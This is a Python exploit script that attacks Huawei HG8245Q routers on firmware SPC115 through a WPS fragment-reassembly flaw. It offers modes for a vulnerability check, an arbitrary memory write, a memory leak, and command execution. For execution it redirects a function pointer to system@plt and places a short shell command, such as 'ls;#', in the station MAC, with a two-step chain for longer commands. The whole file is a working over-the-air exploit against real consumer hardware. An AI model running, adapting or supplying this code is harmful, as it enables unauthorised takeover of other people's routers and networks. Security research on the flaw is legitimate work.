#!/usr/bin/env python3
"""SPC115 probe — drive the HG8245Q V300R017C10SPC115 WPS reassembly chain.

Run from the wifit3 checkout so its drivers/venv are used:

    uv run python ..\\research\\wpsplinter\\probe_spc115.py <bssid> --ssid <ssid> --channel <ch> --mode cap
    uv run python ..\\research\\wpsplinter\\probe_spc115.py <bssid> --ssid <ssid> --channel <ch> --mode arm --cmd "ls;#"
    uv run python ..\\research\\wpsplinter\\probe_spc115.py <bssid> --ssid <ssid> --channel <ch> --mode leak --target 0x5d0d4 --length 64
    uv run python ..\\research\\wpsplinter\\probe_spc115.py <bssid> --ssid <ssid> --channel <ch> --mode write --target 0x5d8f0 --data 0x5d0d4

Modes:
  cap    affectedness check; FRAG_ACK means the capped-but-vulnerable copy path answered
  arm    send_data <- system@plt, command in the station MAC (<=6 bytes, first byte even)
  write  arbitrary byte write; --data accepts hex (deadbeef) or a quoted string
  leak   read --length bytes from --target
  resend experimental long-command setup: one write of send_data=system@plt,
         then a chain that plants the command at frags+0x100 and points
         last_sent at it.  Watch whether the final fragment gets a completion;
         if it does, last_sent was clobbered and the timer will not fire.
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from spc115_carrier import SYSTEM_PLT, fire, _u32  # noqa: E402

from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402


def _parse_bytes(text: str) -> bytes:
    """Hex (deadbeef / 0xdeadbeef) or a literal string."""
    t = text.strip()
    if t.lower().startswith("0x"):
        t = t[2:]
    try:
        return bytes.fromhex(t)
    except ValueError:
        return text.encode("latin-1")


async def _one(iface, ap, args):
    return await asyncio.wait_for(
        fire(iface, ap, mode=args.mode,
             cmd=args.cmd, target=args.target, data=_parse_bytes(args.data) if args.data else b"",
             length=args.length, cap_declared=args.declared, mac=args.mac,
             wait=args.wait),
        timeout=args.wait + 40)


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter present")
        return 1

    iface = ifaces[0]
    if args.card:
        match = [i for i in ifaces if args.card.lower() in f"{i.name} {i.description}".lower()]
        if not match:
            print(f"[-] no card matches {args.card!r}; found {[i.name for i in ifaces]}")
            return 1
        iface = match[0]

    print(f"[*] adapter: {iface.name} ({iface.description})")
    print(f"[*] target : {args.bssid}  ssid={args.ssid!r}  ch={args.channel}")
    print(f"[*] mode   : {args.mode}")

    try:
        if not await iface.connect():
            print("[-] adapter connect failed")
            return 1
    except Exception as exc:
        print(f"[-] adapter connect failed: {exc}")
        return 1

    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel)
    try:
        if args.mode != "resend":
            result = await _one(iface, ap, args)
            print(f"[=] assoc: {result.assoc}  eap_id: {result.eap_id}  frames_sent: {result.frames_sent}")
            print(f"[=] reply: {result.reply}")
            if result.leaked:
                print(f"[=] leaked {len(result.leaked)} bytes:")
                for off in range(0, len(result.leaked), 16):
                    chunk = result.leaked[off:off + 16]
                    hexs = " ".join(f"{b:02x}" for b in chunk)
                    asc = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
                    print(f"    {off:04x}  {hexs:<47}  {asc}")
            return 0

        # ---- resend orchestration: send_data first, then the final chain ----
        cmd = args.cmd.encode("latin-1")
        if not cmd:
            print("[-] resend needs --cmd")
            return 1

        print(f"[*] step 1/2: send_data -> 0x{SYSTEM_PLT:x}")
        r = await _one(iface, ap, argparse.Namespace(**{**vars(args), "mode": "write",
                                                         "target": 0x5D90C,
                                                         "data": _u32(SYSTEM_PLT).hex(),
                                                         "mac": "ls;#"}))
        print(f"    {r.reply}")

        print(f"[*] step 2/2: command in frag1 + last_sent block (silent completion required)")
        r = await _one(iface, ap, argparse.Namespace(**{**vars(args), "mode": "resend",
                                                         "target": None,
                                                         "data": cmd.decode("latin-1"),
                                                         "mac": "ls;#"}))
        print(f"    {r.reply}")
        print("[*] if the final completion was silent, the identity trigger should call system(cmd)")
        return 0
    except asyncio.TimeoutError:
        print("[-] probe timed out")
        return 1
    except Exception as exc:
        logging.exception("probe failed")
        print(f"[-] probe failed: {exc}")
        return 1
    finally:
        try:
            await iface.close()
        except Exception:
            pass


def main() -> int:
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument("bssid")
    p.add_argument("--ssid", default="")
    p.add_argument("--channel", type=int, default=6)
    p.add_argument("--card", default="")
    p.add_argument("--mode", default="cap",
                   choices=["cap", "arm", "write", "leak", "resend"])
    p.add_argument("--cmd", default="ls;#", help="arm: <=6 byte command in the station MAC")
    p.add_argument("--target", type=lambda s: int(s, 0), default=None,
                   help="write/leak/resend target address")
    p.add_argument("--data", default="", help="write payload: hex or string")
    p.add_argument("--length", type=int, default=64, help="leak byte count")
    p.add_argument("--declared", type=lambda s: int(s, 0), default=0x800,
                   help="cap probe LF total (0x800 for SPC115)")
    p.add_argument("--mac", default=None, help="optional station MAC override (command form)")
    p.add_argument("--wait", type=float, default=5.0)
    args = p.parse_args()
    logging.basicConfig(level=logging.INFO, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
